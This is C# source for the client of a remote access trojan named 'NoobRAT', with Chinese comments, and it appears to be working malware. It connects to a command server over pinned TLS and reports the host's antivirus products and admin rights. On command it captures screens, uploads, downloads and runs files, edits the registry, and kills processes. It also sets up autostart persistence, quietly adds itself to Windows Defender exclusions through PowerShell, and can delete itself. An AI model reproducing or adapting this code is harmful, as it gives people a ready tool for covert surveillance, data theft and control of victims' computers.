using System;
using System.Collections.Generic;
using System.Diagnostics;
using System.Drawing;
using System.Drawing.Imaging;
using System.IO;
using System.Linq;
using System.Net.Security;
using System.Net.Sockets;
using System.Runtime.InteropServices;
using System.Security.Authentication;
using System.Security.Cryptography.X509Certificates;
using System.Security.Principal;
using System.Text;
using System.Threading;
using System.Windows.Forms;
using Microsoft.Win32;

namespace NoobRAT.Net
{
    public class ClientCore
    {
        private const string CertPassword = "NoobRAT123456NB666";

        private const string PinnedServerThumbprint = "E4FB2664E0F183626C696A4D780C0BDFB7FC6028";
        private static readonly X509Certificate2 _clientCert = LoadClientCert();

        [DllImport("user32.dll", CharSet = CharSet.Auto)]
        private static extern bool EnumWindows(EnumWindowsProc cb, IntPtr l);
        [DllImport("user32.dll")]
        private static extern bool EnumChildWindows(IntPtr p, EnumChildProc cb, IntPtr l);
        [DllImport("user32.dll", CharSet = CharSet.Auto)]
        private static extern int GetClassName(IntPtr h, StringBuilder b, int n);
        [DllImport("user32.dll")]
        private static extern IntPtr GetWindowDC(IntPtr h);
        [DllImport("user32.dll")]
        private static extern int ReleaseDC(IntPtr h, IntPtr dc);
        [DllImport("gdi32.dll")]
        private static extern bool BitBlt(IntPtr d, int x, int y, int w, int h, IntPtr s, int sx, int sy, int rop);

        private delegate bool EnumWindowsProc(IntPtr h, IntPtr l);
        private delegate bool EnumChildProc(IntPtr h, IntPtr l);

        public void Run()
        {
            ClientStore.Load();
            while (true)
            {
                TcpClient client = null;
                try
                {
                    client = new TcpClient();
#if DEBUG
                    Console.WriteLine("[NoobClient] 正在连接 " + Config.ServerIp + ":" + Config.ServerPort);
#endif
                    client.Connect(Config.ServerIp, Config.ServerPort);

                    var certs = new X509CertificateCollection { _clientCert };
                    var ssl = new SslStream(client.GetStream(), false, ValidateServerCert);
                    ssl.AuthenticateAsClient(Config.ServerIp, certs, SslProtocols.Tls12, false);
#if DEBUG
                    Console.WriteLine("[NoobClient] TLS 握手完成，已上线");
#endif

                    string hello = string.Format(
                        "HELLO|{0}|{1}|{2}|{3}|{4}|{5}|{6}|{7}",
                        Environment.MachineName,
                        Environment.UserName,
                        OsInfo.Detect(),
                        Process.GetCurrentProcess().Id,
                        ClientStore.Group,
                        ClientStore.Remark,
                        ScanSecurity(),
                        IsAdmin() ? "管理员" : "普通用户");
                    Message.Send(ssl, hello, null);

                    // 心跳线程：每 1 秒发送一次 PING
                    var ping = new Thread(() =>
                    {
                        while (client.Connected)
                        {
                            Thread.Sleep(1000);
                            try { Message.Send(ssl, "PING", null); }
                            catch { break; }
                        }
                    }) { IsBackground = true };
                    ping.Start();

                    while (client.Connected)
                    {
                        Message.Receive(ssl, out string header, out byte[] payload);
                        if (header == "SCREENS") { SendScreens(ssl); continue; }
                        if (header == "SCREEN") { SendScreen(ssl, 0); continue; }
                        if (header.StartsWith("SCREEN|"))
                        {
                            int.TryParse(header.Substring("SCREEN|".Length), out int si);
                            SendScreen(ssl, si); continue;
                        }
                        if (header.StartsWith("DESKTOP|"))
                        {
                            int.TryParse(header.Substring("DESKTOP|".Length), out int di);
                            SendDesktop(ssl, di); continue;
                        }
                        if (header == "DELETE") { SelfDelete(); return; }
                        if (header == "EXIT") { Environment.Exit(0); return; }
                        if (header == "RESTART") { Restart(); return; }
                        if (header == "DEFEXCL") { AddDefenderExclusion(ssl); continue; }
                        if (header == "RECONNECT") { break; }
                        if (header == "SHUTDOWN") { RunPower("shutdown.exe", "/s /t 0"); return; }
                        if (header == "REBOOT") { RunPower("shutdown.exe", "/r /t 0"); return; }
                        if (header == "LOGOFF") { RunPower("shutdown.exe", "/l"); return; }
                        if (header == "LOCK") { RunPower("rundll32.exe", "user32.dll,LockWorkStation"); return; }
                        if (header.StartsWith("SETGROUP|"))
                        {
                            ClientStore.SetGroup(header.Substring("SETGROUP|".Length));
                            continue;
                        }
                        if (header.StartsWith("SETREMARK|"))
                        {
                            ClientStore.SetRemark(header.Substring("SETREMARK|".Length));
                            continue;
                        }
                        if (header == "PROCS") { SendProcs(ssl); continue; }
                        if (header.StartsWith("KILL|")) { KillProc(header.Substring("KILL|".Length)); continue; }
                        if (header.StartsWith("REGKEYS|")) { ListRegKeys(ssl, header.Substring("REGKEYS|".Length)); continue; }
                        if (header.StartsWith("REGVALS|")) { ListRegVals(ssl, header.Substring("REGVALS|".Length)); continue; }
                        if (header.StartsWith("REGADD|")) { RegAdd(ssl, header.Substring("REGADD|".Length), payload); continue; }
                        if (header.StartsWith("REGNEWKEY|")) { RegNewKey(ssl, header.Substring("REGNEWKEY|".Length)); continue; }
                        if (header.StartsWith("REGDELKEY|")) { RegDelKey(header.Substring("REGDELKEY|".Length)); continue; }
                        if (header.StartsWith("REGDELVAL|")) { RegDelVal(header.Substring("REGDELVAL|".Length)); continue; }
                        if (header == "TASKS") { SendTasks(ssl); continue; }
                        if (header.StartsWith("AUTOREG|")) { AutoReg(header.Substring("AUTOREG|".Length)); continue; }
                        if (header.StartsWith("AUTOTASK|")) { AutoTask(header.Substring("AUTOTASK|".Length)); continue; }
                        if (header == "DRIVES") { SendDrives(ssl); continue; }
                        if (header.StartsWith("LIST|")) { ListDir(ssl, header.Substring("LIST|".Length)); continue; }
                        if (header.StartsWith("DOWNLOAD|")) { SendFile(ssl, header.Substring("DOWNLOAD|".Length)); continue; }
                        if (header.StartsWith("UPLOAD|")) { ReceiveFile(ssl, header.Substring("UPLOAD|".Length)); continue; }
                        if (header.StartsWith("RUN|")) { RunFile(header.Substring("RUN|".Length)); continue; }
                        if (header.StartsWith("DEL|")) { DeleteFile(header.Substring("DEL|".Length)); continue; }
                        if (header.StartsWith("RENAME|"))
                        {
                            var p = header.Substring("RENAME|".Length).Split('|');
                            if (p.Length >= 2) RenameFile(p[0], p[1]);
                            continue;
                        }
                    }
                }
                catch (Exception ex)
                {
                    string err = ex.Message;
#if DEBUG
                    Console.WriteLine("[NoobClient] 连接异常：" + err);
#endif
                    // 断线后 10 秒重连
                    Thread.Sleep(10000);
                }
                finally
                {
                    try { client?.Close(); } catch { }
                }
            }
        }

        private static X509Certificate2 LoadClientCert()
        {
            var asm = typeof(ClientCore).Assembly;
            string resName = Array.Find(asm.GetManifestResourceNames(), n => n.EndsWith("client.pfx"));
            byte[] pfxBytes;
            using (var rs = asm.GetManifestResourceStream(resName))
            using (var ms = new MemoryStream())
            {
                rs.CopyTo(ms);
                pfxBytes = ms.ToArray();
            }
            return new X509Certificate2(pfxBytes, CertPassword,
                X509KeyStorageFlags.MachineKeySet | X509KeyStorageFlags.Exportable);
        }

        // mTLS：校验服务端证书指纹是否为固定指纹
        private static bool ValidateServerCert(object sender, X509Certificate cert, X509Chain chain, SslPolicyErrors errors)
        {
            if (cert == null) return false;
            using (var x = new X509Certificate2(cert))
            {
                return string.Equals(x.Thumbprint, PinnedServerThumbprint, StringComparison.OrdinalIgnoreCase);
            }
        }

        private static bool IsAdmin()
        {
            try
            {
                using (var identity = WindowsIdentity.GetCurrent())
                {
                    var principal = new WindowsPrincipal(identity);
                    return principal.IsInRole(WindowsBuiltInRole.Administrator);
                }
            }
            catch { return false; }
        }

        private static void SendDrives(Stream stream)
        {
            try
            {
                Message.Send(stream, "DRIVES|" + string.Join("|", Directory.GetLogicalDrives()), null);
            }
            catch (Exception ex)
            {
                Message.Send(stream, "ERR|" + ex.Message, null);
            }
        }

        private static void ListDir(Stream stream, string path)
        {
            var lines = new List<string>();
            try
            {
                var di = new DirectoryInfo(path);
                foreach (var d in di.EnumerateDirectories())
                    lines.Add("DIR|" + d.Name + "|0|" + d.LastWriteTime.Ticks);
                foreach (var f in di.EnumerateFiles())
                    lines.Add("FILE|" + f.Name + "|" + f.Length + "|" + f.LastWriteTime.Ticks);
                Message.Send(stream, "LIST|" + path, System.Text.Encoding.UTF8.GetBytes(string.Join("\n", lines)));
            }
            catch (Exception ex)
            {
                Message.Send(stream, "LISTERR|" + ex.Message, null);
            }
        }

        private static void SendFile(Stream stream, string path)
        {
            try
            {
                var fi = new FileInfo(path);
                using (var fs = File.OpenRead(path))
                {
                    var buf = new byte[65536];
                    int idx = 0;
                    int read;
                    while ((read = fs.Read(buf, 0, buf.Length)) > 0)
                    {
                        var chunk = new byte[read];
                        Array.Copy(buf, chunk, read);
                        Message.Send(stream, $"FILE|{fi.Name}|{idx}|{(read < buf.Length ? 1 : 0)}", chunk);
                        idx++;
                    }
                }
                Message.Send(stream, $"FILE|DONE|{fi.Name}|{fi.Length}", null);
            }
            catch (Exception ex)
            {
                Message.Send(stream, "ERR|" + ex.Message, null);
            }
        }

        private static void ReceiveFile(Stream stream, string remotePath)
        {
            try
            {
                using (var fs = new FileStream(remotePath, FileMode.Create, FileAccess.Write))
                {
                    while (true)
                    {
                        Message.Receive(stream, out string h, out byte[] pay);
                        if (h.StartsWith("FILE|"))
                        {
                            fs.Write(pay, 0, pay.Length);
                        }
                        else if (h == "FILE|DONE") { break; }
                        else if (h.StartsWith("ERR|")) { break; }
                    }
                }
                Message.Send(stream, "UPLOADOK", null);
            }
            catch (Exception ex)
            {
                Message.Send(stream, "ERR|" + ex.Message, null);
            }
        }

        private static void RunFile(string path)
        {
            try
            {
                Process.Start(new ProcessStartInfo(path)
                {
                    WorkingDirectory = Path.GetDirectoryName(path),
                    UseShellExecute = true
                });
            }
            catch { }
        }

        private static void DeleteFile(string path)
        {
            try
            {
                if (Directory.Exists(path)) Directory.Delete(path, true);
                else if (File.Exists(path)) File.Delete(path);
            }
            catch { }
        }

        private static void RenameFile(string oldPath, string newPath)
        {
            try
            {
                if (File.Exists(oldPath)) File.Move(oldPath, newPath);
                else if (Directory.Exists(oldPath)) Directory.Move(oldPath, newPath);
            }
            catch { }
        }

        private static string ScanSecurity()
        {
            var map = new Dictionary<string, string>(StringComparer.OrdinalIgnoreCase)
            {
                {"360safe", "360安全卫士"}, {"360tray", "360安全卫士"}, {"360sd", "360杀毒"},
                {"360rps", "360主动防御"}, {"zhudongfangyu", "360主动防御"}, {"360doctor", "360医师"},
                {"hipstray", "火绒安全"}, {"hipsdaemon", "火绒安全"}, {"wsctrlsvc", "火绒安全"}, {"huorong", "火绒安全"},
                {"msmpeng", "Windows Defender"}, {"securityhealthservice", "Windows Defender"},
                {"msascui", "Windows Defender"}, {"nissrv", "Windows Defender"},
                {"qqpctray", "腾讯电脑管家"}, {"qqpcrtp", "腾讯电脑管家"}, {"qqpcmgr", "腾讯电脑管家"},
                {"ksafe", "金山毒霸"}, {"ksstray", "金山毒霸"}, {"kislive", "金山毒霸"}, {"kwatch", "金山毒霸"},
                {"avp", "卡巴斯基"}, {"mcshield", "迈克菲"}, {"mcafee", "迈克菲"},
                {"ravmond", "瑞星杀毒"}, {"rsagent", "瑞星杀毒"}, {"rstray", "瑞星杀毒"},
                {"2345safe", "2345安全卫士"}
            };
            var labels = new List<string>();
            try
            {
                foreach (var p in Process.GetProcesses())
                {
                    if (map.TryGetValue(p.ProcessName, out string label) && !labels.Contains(label))
                        labels.Add(label);
                }
            }
            catch { }
            return labels.Count == 0 ? "无" : string.Join("、", labels);
        }

        private void SendScreens(Stream stream)
        {
            try
            {
                var parts = new List<string>();
                var screens = Screen.AllScreens;
                for (int i = 0; i < screens.Length; i++)
                {
                    var b = screens[i].Bounds;
                    parts.Add($"{screens[i].DeviceName}|{b.X}|{b.Y}|{b.Width}|{b.Height}");
                }
                Message.Send(stream, "SCREENS|" + string.Join("|", parts), null);
            }
            catch (Exception ex)
            {
                Message.Send(stream, "ERR|" + ex.Message, null);
            }
        }

        private void SendScreen(Stream stream, int screenIndex)
        {
            try
            {
                byte[] jpeg = CaptureScreen(screenIndex);
                if (jpeg != null) Message.Send(stream, "SCREEN|FRAME", jpeg);
            }
            catch { }
        }

        private void SendDesktop(Stream stream, int screenIndex)
        {
            // 后台桌面：渲染当前壁纸层，不含前台窗口；取不到壁纸再回退整屏截图
            try
            {
                byte[] jpeg = CaptureDesktopWallpaper(screenIndex);
                if (jpeg != null) Message.Send(stream, "DESKTOP|FRAME", jpeg);
            }
            catch { }
        }

        private byte[] CaptureScreen(int screenIndex)
        {
            var screens = Screen.AllScreens;
            if (screenIndex < 0 || screenIndex >= screens.Length) screenIndex = 0;
            Rectangle bounds = screens[screenIndex].Bounds;
            using (var full = new Bitmap(bounds.Width, bounds.Height))
            {
                using (var g0 = Graphics.FromImage(full))
                {
                    g0.CopyFromScreen(bounds.Location, Point.Empty, bounds.Size);
                }
                return EncodeJpeg(full);
            }
        }

        // 后台桌面：注册表壁纸渲染为底图，叠加 Progman 下 SysListView32 的图标层，不含前台窗口
        private byte[] CaptureDesktopWallpaper(int screenIndex)
        {
            var screens = Screen.AllScreens;
            if (screenIndex < 0 || screenIndex >= screens.Length) screenIndex = 0;
            Rectangle bounds = screens[screenIndex].Bounds;

            string wpPath = null;
            string style = "4";
            try
            {
                using (var key = Registry.CurrentUser.OpenSubKey(@"Control Panel\Desktop"))
                {
                    if (key != null)
                    {
                        wpPath = key.GetValue("WallPaper") as string;
                        var s = key.GetValue("WallpaperStyle");
                        if (s != null) style = s.ToString();
                    }
                }
            }
            catch { }

            Bitmap wall = null;
            Bitmap icon = null;
            Bitmap composite = null;
            try
            {
                wall = new Bitmap(bounds.Width, bounds.Height, PixelFormat.Format32bppArgb);
                using (var g = Graphics.FromImage(wall))
                {
                    g.Clear(Color.Black);
                    g.InterpolationMode = System.Drawing.Drawing2D.InterpolationMode.HighQualityBicubic;
                    if (!string.IsNullOrWhiteSpace(wpPath) && File.Exists(wpPath))
                    {
                        using (var img = Image.FromFile(wpPath))
                            DrawWallpaper(g, img, bounds, style);
                    }
                }

                icon = CaptureIconLayer(bounds);
                composite = CompositeDesktop(wall, icon);
                return EncodeJpeg(composite);
            }
            catch
            {
                return CaptureScreen(screenIndex);
            }
            finally
            {
                if (composite != null) composite.Dispose();
                if (icon != null) icon.Dispose();
                if (wall != null) wall.Dispose();
            }
        }

        // 定位桌面图标所在的 SysListView32 子窗口
        private IntPtr FindDesktopListView()
        {
            IntPtr prog = IntPtr.Zero;
            EnumWindows((h, l) =>
            {
                var sb = new StringBuilder(256);
                GetClassName(h, sb, 256);
                if (sb.ToString() == "Progman") { prog = h; return false; }
                return true;
            }, IntPtr.Zero);

            IntPtr lv = IntPtr.Zero;
            if (prog != IntPtr.Zero)
            {
                EnumChildWindows(prog, (h, l) =>
                {
                    var sb = new StringBuilder(256);
                    GetClassName(h, sb, 256);
                    if (sb.ToString() == "SysListView32") { lv = h; return false; }
                    return true;
                }, IntPtr.Zero);
            }
            return lv;
        }

        // 单独截取桌面图标层（背景为黑色，后续做黑底透明合成）
        private Bitmap CaptureIconLayer(Rectangle bounds)
        {
            IntPtr lv = FindDesktopListView();
            if (lv == IntPtr.Zero) return null;

            var bmp = new Bitmap(bounds.Width, bounds.Height, PixelFormat.Format32bppArgb);
            IntPtr hdc = GetWindowDC(lv);
            try
            {
                using (var g = Graphics.FromImage(bmp))
                {
                    IntPtr dest = g.GetHdc();
                    BitBlt(dest, 0, 0, bounds.Width, bounds.Height, hdc, 0, 0, 0x00CC0020);
                    g.ReleaseHdc(dest);
                }
            }
            finally
            {
                ReleaseDC(lv, hdc);
            }
            return bmp;
        }

        // 把图标层黑底抠掉，叠加到壁纸底图上
        private Bitmap CompositeDesktop(Bitmap wall, Bitmap icon)
        {
            int w = wall.Width, h = wall.Height;
            var output = new Bitmap(w, h, PixelFormat.Format32bppArgb);
            if (icon == null)
            {
                using (var g = Graphics.FromImage(output)) g.DrawImage(wall, 0, 0, w, h);
                return output;
            }

            var rect = new Rectangle(0, 0, w, h);
            var wd = wall.LockBits(rect, ImageLockMode.ReadOnly, PixelFormat.Format32bppArgb);
            var id = icon.LockBits(rect, ImageLockMode.ReadOnly, PixelFormat.Format32bppArgb);
            var od = output.LockBits(rect, ImageLockMode.WriteOnly, PixelFormat.Format32bppArgb);
            int len = wd.Stride * h;
            var wb = new byte[len];
            var ib = new byte[len];
            var ob = new byte[len];
            Marshal.Copy(wd.Scan0, wb, 0, len);
            Marshal.Copy(id.Scan0, ib, 0, len);

            for (int i = 0; i < len; i += 4)
            {
                int b = ib[i], gv = ib[i + 1], r = ib[i + 2];
                bool transparent = r < 28 && gv < 28 && b < 28;
                if (transparent)
                {
                    ob[i] = wb[i]; ob[i + 1] = wb[i + 1]; ob[i + 2] = wb[i + 2]; ob[i + 3] = 255;
                }
                else
                {
                    ob[i] = ib[i]; ob[i + 1] = ib[i + 1]; ob[i + 2] = ib[i + 2]; ob[i + 3] = 255;
                }
            }

            Marshal.Copy(ob, 0, od.Scan0, len);
            output.UnlockBits(od);
            icon.UnlockBits(id);
            wall.UnlockBits(wd);
            return output;
        }

        private void DrawWallpaper(Graphics g, Image wall, Rectangle b, string style)
        {
            int w = wall.Width, h = wall.Height;
            double sx = (double)b.Width / w;
            double sy = (double)b.Height / h;

            switch (style)
            {
                case "0": // 平铺
                    for (int x = 0; x < b.Width; x += w)
                        for (int y = 0; y < b.Height; y += h)
                            g.DrawImage(wall, x, y);
                    break;
                case "1": // 居中
                    g.DrawImage(wall, (b.Width - w) / 2, (b.Height - h) / 2);
                    break;
                case "2": // 拉伸
                    g.DrawImage(wall, 0, 0, b.Width, b.Height);
                    break;
                case "3": // 适应（留白）
                    {
                        double sc = Math.Min(sx, sy);
                        int dw = (int)(w * sc), dh = (int)(h * sc);
                        g.DrawImage(wall, (b.Width - dw) / 2, (b.Height - dh) / 2, dw, dh);
                        break;
                    }
                default: // 4 填充 / 5 跨区 / 10 填充（裁剪铺满）
                    {
                        double sc = Math.Max(sx, sy);
                        int dw = (int)(w * sc), dh = (int)(h * sc);
                        g.DrawImage(wall, (b.Width - dw) / 2, (b.Height - dh) / 2, dw, dh);
                        break;
                    }
            }
        }

        private byte[] EncodeJpeg(Bitmap full)
        {
            double scale = Math.Min(1.0, 960.0 / full.Width);
            int outW = (int)(full.Width * scale);
            int outH = (int)(full.Height * scale);
            using (var bmp = new Bitmap(outW, outH))
            {
                using (var g1 = Graphics.FromImage(bmp))
                {
                    g1.InterpolationMode = System.Drawing.Drawing2D.InterpolationMode.HighQualityBicubic;
                    g1.DrawImage(full, 0, 0, outW, outH);
                }
                using (var ms = new MemoryStream())
                {
                    ImageCodecInfo jpeg = ImageCodecInfo.GetImageEncoders()
                        .First(x => x.MimeType == "image/jpeg");
                    var ep = new EncoderParameters(1);
                    ep.Param[0] = new EncoderParameter(System.Drawing.Imaging.Encoder.Quality, 70L);
                    bmp.Save(ms, jpeg, ep);
                    return ms.ToArray();
                }
            }
        }

        private void Restart()
        {
            try
            {
                string exe = Process.GetCurrentProcess().MainModule.FileName;
                Process.Start(new ProcessStartInfo(exe)
                {
                    WorkingDirectory = Path.GetDirectoryName(exe),
                    CreateNoWindow = true,
                    WindowStyle = ProcessWindowStyle.Hidden
                });
            }
            catch { }
            Environment.Exit(0);
        }

        // 把自身 exe 加入 Windows Defender 排除路径，结果回传服务端
        private static void AddDefenderExclusion(Stream stream)
        {
            try
            {
                string self = Process.GetCurrentProcess().MainModule.FileName;
                string escaped = self.Replace("'", "''");
                string ps = "[Console]::OutputEncoding=[System.Text.Encoding]::UTF8; Add-MpPreference -ExclusionPath '" + escaped + "'";

                var psi = new ProcessStartInfo
                {
                    FileName = "powershell.exe",
                    Arguments = "-NoProfile -NonInteractive -ExecutionPolicy Bypass -Command \"" + ps + "\"",
                    CreateNoWindow = true,
                    WindowStyle = ProcessWindowStyle.Hidden,
                    UseShellExecute = false,
                    RedirectStandardOutput = true,
                    RedirectStandardError = true
                };

                using (var p = Process.Start(psi))
                {
                    string outText = p.StandardOutput.ReadToEnd();
                    string errText = p.StandardError.ReadToEnd();
                    p.WaitForExit(15000);

                    if (p.ExitCode == 0)
                        Message.Send(stream, "DEFEXCL_OK", Encoding.UTF8.GetBytes(self));
                    else
                        Message.Send(stream, "DEFEXCL_ERR",
                            Encoding.UTF8.GetBytes("exit=" + p.ExitCode + " " + outText.Trim() + " " + errText.Trim()));
                }
            }
            catch (Exception ex)
            {
                Message.Send(stream, "DEFEXCL_ERR", Encoding.UTF8.GetBytes(ex.Message));
            }
        }

        private static void RunPower(string file, string args)
        {
            try
            {
                Process.Start(new ProcessStartInfo(file, args)
                {
                    CreateNoWindow = true,
                    WindowStyle = ProcessWindowStyle.Hidden
                });
            }
            catch { }
        }

        // ---------- 进程管理 ----------

        private static void SendProcs(Stream stream)
        {
            try
            {
                var lines = new List<string>();
                foreach (var p in Process.GetProcesses())
                {
                    try
                    {
                        string title = "";
                        bool hasWindow = false;
                        try
                        {
                            title = p.MainWindowTitle ?? "";
                            hasWindow = !string.IsNullOrEmpty(title) && p.MainWindowHandle != IntPtr.Zero;
                        }
                        catch { }
                        title = title.Replace('\n', ' ').Replace('\r', ' ').Replace('|', ' ');
                        lines.Add($"{p.Id}|{p.ProcessName}|{title}|{(hasWindow ? 1 : 0)}");
                    }
                    catch { }
                }
                Message.Send(stream, "PROCS|", System.Text.Encoding.UTF8.GetBytes(string.Join("\n", lines)));
            }
            catch (Exception ex)
            {
                Message.Send(stream, "ERR|" + ex.Message, null);
            }
        }

        private static void KillProc(string pidText)
        {
            try
            {
                if (!int.TryParse(pidText, out int pid)) return;
                var p = Process.GetProcessById(pid);
                p.Kill();
            }
            catch { }
        }

        // ---------- 注册表 ----------

        private static RegistryKey OpenHive(string hive)
        {
            switch (hive)
            {
                case "HKLM": return Registry.LocalMachine;
                case "HKCR": return Registry.ClassesRoot;
                case "HKU": return Registry.Users;
                default: return Registry.CurrentUser;
            }
        }

        private static void ListRegKeys(Stream stream, string param)
        {
            try
            {
                var p = param.Split('|');
                string hive = p.Length > 0 ? p[0] : "HKCU";
                string path = p.Length > 1 ? p[1] : "";
                using (var k = OpenHive(hive).OpenSubKey(path))
                {
                    string[] names = k == null ? new string[0] : k.GetSubKeyNames();
                    Message.Send(stream, "REGKEYS|", System.Text.Encoding.UTF8.GetBytes(string.Join("\n", names)));
                }
            }
            catch (Exception ex)
            {
                Message.Send(stream, "REGERR|" + ex.Message, null);
            }
        }

        private static void ListRegVals(Stream stream, string param)
        {
            try
            {
                var p = param.Split('|');
                string hive = p.Length > 0 ? p[0] : "HKCU";
                string path = p.Length > 1 ? p[1] : "";
                var lines = new List<string>();
                using (var k = OpenHive(hive).OpenSubKey(path))
                {
                    if (k != null)
                    {
                        foreach (string name in k.GetValueNames())
                        {
                            var kind = k.GetValueKind(name);
                            object val = k.GetValue(name);
                            string data = val == null ? "" : val.ToString();
                            data = data.Replace('\n', ' ').Replace('\r', ' ').Replace('|', ' ');
                            string disp = name == "" ? "(默认)" : name;
                            lines.Add($"{disp}|{kind}|{data}");
                        }
                    }
                }
                Message.Send(stream, "REGVALS|", System.Text.Encoding.UTF8.GetBytes(string.Join("\n", lines)));
            }
            catch (Exception ex)
            {
                Message.Send(stream, "REGERR|" + ex.Message, null);
            }
        }

        private static void RegAdd(Stream stream, string param, byte[] payload)
        {
            try
            {
                var p = param.Split('|');
                string hive = p.Length > 0 ? p[0] : "HKCU";
                string path = p.Length > 1 ? p[1] : "";
                string name = p.Length > 2 ? p[2] : "";
                string kindText = p.Length > 3 ? p[3] : "String";
                string data = System.Text.Encoding.UTF8.GetString(payload ?? new byte[0]);

                using (var k = OpenHive(hive).CreateSubKey(path))
                {
                    RegistryValueKind kind = RegistryValueKind.String;
                    if (kindText == "DWord") kind = RegistryValueKind.DWord;
                    else if (kindText == "ExpandString") kind = RegistryValueKind.ExpandString;
                    else if (kindText == "Binary") kind = RegistryValueKind.Binary;
                    else if (kindText == "QWord") kind = RegistryValueKind.QWord;

                    if (kind == RegistryValueKind.DWord)
                    {
                        uint.TryParse(data, out uint dw);
                        k.SetValue(name, dw, kind);
                    }
                    else if (kind == RegistryValueKind.QWord)
                    {
                        ulong.TryParse(data, out ulong qw);
                        k.SetValue(name, qw, kind);
                    }
                    else if (kind == RegistryValueKind.Binary)
                    {
                        k.SetValue(name, System.Text.Encoding.UTF8.GetBytes(data), kind);
                    }
                    else
                    {
                        k.SetValue(name, data, kind);
                    }
                }
                Message.Send(stream, "REGOK", null);
            }
            catch (Exception ex)
            {
                Message.Send(stream, "REGERR|" + ex.Message, null);
            }
        }

        private static void RegNewKey(Stream stream, string param)
        {
            try
            {
                var p = param.Split('|');
                string hive = p.Length > 0 ? p[0] : "HKCU";
                string path = p.Length > 1 ? p[1] : "";
                using (var k = OpenHive(hive).CreateSubKey(path)) { }
                Message.Send(stream, "REGOK", null);
            }
            catch (Exception ex)
            {
                Message.Send(stream, "REGERR|" + ex.Message, null);
            }
        }

        private static void RegDelKey(string param)
        {
            try
            {
                var p = param.Split('|');
                string hive = p.Length > 0 ? p[0] : "HKCU";
                string path = p.Length > 1 ? p[1] : "";
                using (var root = OpenHive(hive))
                {
                    root.DeleteSubKeyTree(path, false);
                }
            }
            catch { }
        }

        private static void RegDelVal(string param)
        {
            try
            {
                var p = param.Split('|');
                string hive = p.Length > 0 ? p[0] : "HKCU";
                string path = p.Length > 1 ? p[1] : "";
                string name = p.Length > 2 ? p[2] : "";
                using (var k = OpenHive(hive).OpenSubKey(path, true))
                {
                    if (k != null) k.DeleteValue(name, false);
                }
            }
            catch { }
        }

        // ---------- 计划任务 ----------

        private static void SendTasks(Stream stream)
        {
            try
            {
                var lines = new List<string>();
                var psi = new ProcessStartInfo("schtasks.exe", "/Query /FO CSV /NH")
                {
                    CreateNoWindow = true,
                    WindowStyle = ProcessWindowStyle.Hidden,
                    RedirectStandardOutput = true,
                    UseShellExecute = false
                };
                using (var pr = Process.Start(psi))
                {
                    string output = pr.StandardOutput.ReadToEnd();
                    pr.WaitForExit(5000);
                    foreach (var raw in output.Split('\n'))
                    {
                        if (string.IsNullOrWhiteSpace(raw)) continue;
                        var cols = CsvSplit(raw.TrimEnd('\r'));
                        if (cols.Length >= 3)
                            lines.Add($"{cols[0].Trim('\\')}|{cols[2]}|{cols[1]}");
                        else if (cols.Length >= 1)
                            lines.Add($"{cols[0].Trim('\\')}||");
                    }
                }
                Message.Send(stream, "TASKS|", System.Text.Encoding.UTF8.GetBytes(string.Join("\n", lines)));
            }
            catch (Exception ex)
            {
                Message.Send(stream, "ERR|" + ex.Message, null);
            }
        }

        private static string[] CsvSplit(string line)
        {
            var cols = new List<string>();
            var cur = new System.Text.StringBuilder();
            bool inQ = false;
            for (int i = 0; i < line.Length; i++)
            {
                char c = line[i];
                if (c == '"') { inQ = !inQ; continue; }
                if (c == ',' && !inQ) { cols.Add(cur.ToString()); cur.Clear(); continue; }
                cur.Append(c);
            }
            cols.Add(cur.ToString());
            return cols.ToArray();
        }

        // ---------- 开机自启 ----------

        private static string BuildAction(string exePath, string workDir)
        {
            if (string.IsNullOrWhiteSpace(workDir))
                return "\"" + exePath + "\"";
            return "cmd.exe /c start \"\" /D \"" + workDir + "\" \"" + exePath + "\"";
        }

        private static void AutoReg(string param)
        {
            try
            {
                var p = param.Split('|');
                string hive = p[0];
                string runKey = p[1];
                string name = p[2];
                string exePath = p[3];
                string workDir = p.Length > 4 ? p[4] : "";
                using (var k = OpenHive(hive).CreateSubKey(runKey))
                {
                    k.SetValue(name, BuildAction(exePath, workDir), RegistryValueKind.String);
                }
            }
            catch { }
        }

        private static void AutoTask(string param)
        {
            try
            {
                var p = param.Split('|');
                string taskName = p[0];
                string exePath = p[1];
                string workDir = p.Length > 2 ? p[2] : "";
                string action = BuildAction(exePath, workDir);
                string args = $"/Create /TN \"{taskName}\" /TR \"{action}\" /SC ONLOGON /F";
                Process.Start(new ProcessStartInfo("schtasks.exe", args)
                {
                    CreateNoWindow = true,
                    WindowStyle = ProcessWindowStyle.Hidden
                });
            }
            catch { }
        }

        private void SelfDelete()
        {
            try
            {
                ClientStore.Cleanup();
                string exePath = Process.GetCurrentProcess().MainModule.FileName;
                string batPath = Path.Combine(Path.GetTempPath(), Guid.NewGuid().ToString("N") + ".bat");

                string bat =
                    "@echo off\r\n" +
                    ":loop\r\n" +
                    "timeout /t 1 /nobreak >nul\r\n" +
                    "del /f /q \"" + exePath + "\"\r\n" +
                    "if exist \"" + exePath + "\" goto loop\r\n" +
                    "del /f /q \"" + batPath + "\"\r\n";
                File.WriteAllText(batPath, bat);

                Process.Start(new ProcessStartInfo("cmd.exe", "/c \"" + batPath + "\"")
                {
                    CreateNoWindow = true,
                    WindowStyle = ProcessWindowStyle.Hidden
                });
            }
            catch { }
            Environment.Exit(0);
        }
    }
}
